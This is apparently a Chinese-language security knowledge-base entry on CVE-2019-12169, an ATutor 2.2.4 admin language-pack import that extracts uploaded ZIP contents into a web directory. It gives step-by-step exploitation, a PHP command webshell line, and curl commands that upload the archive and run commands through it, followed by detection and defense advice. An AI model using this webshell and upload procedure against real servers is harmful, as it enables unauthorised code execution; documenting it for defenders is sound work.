---
id: web-generic-file-upload-atutor-language-import-zip-extract-webshell
title: ATutor 后台语言包导入上传 ZIP：PclZip 解压不校验包内文件，PHP 落入 content/import 直接执行（CVE-2019-12169）
type: scenario
domain: web
path: web/generic/file-upload
technique: atutor-language-import-zip-extract-webshell
tags:
- web
- php
- file-upload
- zip
- pclzip
- webshell
- admin
- cve-2019-12169
cve:
- CVE-2019-12169
severity: high
confidence: high
affected_versions: ATutor 2.2.4（原文标注）
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1189
  verified_at: '2026-12-13T20:48:09+08:00'
  notes: 已对照原文及全部20张图片核对；语言包导入解压落盘与访问phpinfo实测一致；主题/题目/补丁导入变体原文仅代码或部分实测
url: /docs/web/generic/file-upload/web-generic-file-upload-atutor-language-import-zip-extract-webshell/
draft: false
kb_aliases:
- ATutor 语言包导入 getshell
- ATutor PclZip 任意文件上传
- language_import.php 上传 poc.zip
- content/import webshell
- 压缩包导入不校验包内文件
---

## 一句话结论

ATutor 2.2.4 后台「语言包导入」（`mods/_core/languages/language_import.php`，CVE-2019-12169）只校验上传的是否为已上传文件，不校验 ZIP 包内条目；服务端用 PclZip 把压缩包原样解压到 Web 可访问的 `content/import/` 下，攻击者打包一个 `poc/poc.php` 上传后访问 `/ATutor/content/import/poc/poc.php` 即获得 PHP 代码执行。

## 原理

- **导入即任意解压**：`language_import.php` 在第 35~42 行判断 `isset($_POST['submit']) && is_uploaded_file($_FILES['file']['tmp_name'])` 后直接调用 `$languageManager->import($_FILES['file']['tmp_name'])`，全程没有扩展名、MIME 或包内容的任何校验。
- **PclZip 按条目原样落盘**：`import($filename)` 中执行 `$archive = new PclZip($filename)` 和 `$archive->extract(PCLZIP_OPT_PATH, $import_path)`，其中 `$import_path = AT_CONTENT_DIR . 'import/'`。`PCLZIP_OPT_PATH` 只是指定「解压到哪个目录」，ZIP 条目名（含子目录）由攻击者完全控制，包内 `.php` 文件会按其条目路径原样写入，解压器不做任何文件类型过滤。
- **落盘目录在 Web 根内**：`content/import/` 位于应用 Web 根之下，解压出的 PHP 文件可被 URL 直接请求并交给 PHP 解析——不需要再借助文件包含等二次条件。
- **为什么是完整 RCE**：导入功能对上传的 zip 本身也不限制内容，写进去的 webshell 以 Web 服务账户权限持久存在，可继续执行系统命令。
- **前提是后台权限**：入口文件开头有 `admin_authenticate(AT_ADMIN_PRIV_LANGUAGES)`，需要 ATutor 管理员（System Preferences → Languages → Import）才能触达上传点。

## 触发条件

- 目标运行 ATutor 2.2.4（或同功能实现未修复的版本），攻击者持有管理员账号/会话。
- 可访问 `mods/_core/languages/language_import.php`（或后台 System Preferences → Languages → Import 页面）。
- `content/` 目录可写，且 Web 服务器对 `content/import/` 下的 `.php` 正常解析（默认部署满足）。
- 上传通道未拦截 ZIP 内的 PHP 内容。

## 利用步骤

1. 本地写入 `poc.php`：`<?php phpinfo(); ?>`（或 `<?php system($_GET['cmd']); ?>`）。
2. 连同目录一起打包，使 ZIP 内条目为 `poc/poc.php`：`zip -r poc.zip poc/`。
3. 以管理员会话访问 `http://target/ATutor/mods/_core/languages/language_import.php`，在「Import a New Language」处选择 `poc.zip` 并点击 Import。
4. 服务端进入 `import()`：`$import_path = AT_CONTENT_DIR.'import/'`，`PclZip::extract(PCLZIP_OPT_PATH, $import_path)` 把 `poc/poc.php` 解压到 `content/import/poc/poc.php`。
5. 访问 `http://target/ATutor/content/import/poc/poc.php` 触发，返回 phpinfo 即确认 RCE；替换为命令执行 webshell 继续利用。

## PoC

```bash
# poc.php 内容：<?php phpinfo(); ?>
# 打包（ZIP 内条目带子目录 poc/）
zip -r poc.zip poc/

# 后台导入请求（示意，需有效管理员会话 Cookie）
curl -b 'ATutorID=<admin_session>' \
     -F 'submit=1' -F 'file=@poc.zip;type=application/zip' \
     'http://target/ATutor/mods/_core/languages/language_import.php'

# 访问解压后的 webshell
curl 'http://target/ATutor/content/import/poc/poc.php?cmd=id'
```

说明：原文用 phpinfo 验证；ZIP 内子目录名可任意替换，最终 URL 随条目路径变化。PoC 未在本机执行。

## 变体与关联

- **同应用多入口**：ATutor 几乎所有 import 接口都在后台用 PclZip 解压上传的 zip，且同样不校验包内文件。原文实测主题导入 `mods/_core/themes/import.php` 也能把 `poc.php` 解压进 `themes/` 目录（示例落点 `themes/poc/poc.php`），只是 `extract($import_path)` 的调用形式不同、落点目录不同。
- **代码层面未实测的入口**：`mods/_standard/tests/question_import.php` 的题目导入虽传了 `PCLZIP_CB_PRE_EXTRACT` 回调（注释称过滤 php 文件），但回调是否严格、能否用 `.phtml/.php5` 等后缀绕过，原文未验证；`mods/_standard/patcher/index_admin.php` 的补丁导入把 zip 解压到 `content/patcher`，代码中未见条目过滤，原文未实测。遇到具体目标时应按回调实现与 Web 解析规则再确认。
- **主题导入的 URL 分支**：同一 `import_theme()` 还支持填写 URL，`file_get_contents($_POST['url'])` 后按 URL basename 写入 `AT_CONTENT_DIR`，属于「远程拉取落盘」方向的任意文件写，原文未展开验证。
- **通用模式**：[[web-generic-file-upload-cms-addon-info-php-zip-installer-rce]]、[[web-generic-file-upload-pluck-installmodule-zip-webshell]]、[[web-generic-file-upload-opensns-admin-theme-zip-upload-webshell]] 等为「后台导入/安装功能接收 ZIP 并解压到 Web 目录」的同模式不同应用案例；本卡差异点是 PclZip + `content/import/` 落点与 CVE-2019-12169 具名漏洞。
- **边界**：需要管理员权限；若部署把 `content/` 设为不可执行/不可访问，或导入后清理了导入目录，则需换同应用其他 import 入口或其他落地点。

## 检测与防御

- **检测**：审计 `content/import/`、`themes/` 等导入目录下新出现的 `.php` 文件与目录；Web 日志中对 `/content/import/*.php`、`/themes/*/*.php` 的直接访问及 `cmd=` 等参数；后台语言包/主题导入操作与随后异常请求的关联；ZIP 上传请求体中出现 PHP 文件条目。
- **防御**：导入功能对压缩包做内容审核——仅允许预期扩展名（语言包/主题资源），拒绝任何脚本文件与可疑路径条目；解压到 Web 根之外的隔离目录，校验后再按需复制；`content/`、`themes/` 等目录禁止脚本解析；语言包导入限制为受信任来源（官方仓库/签名包）；管理员强口令与 MFA，及时升级修复版本。
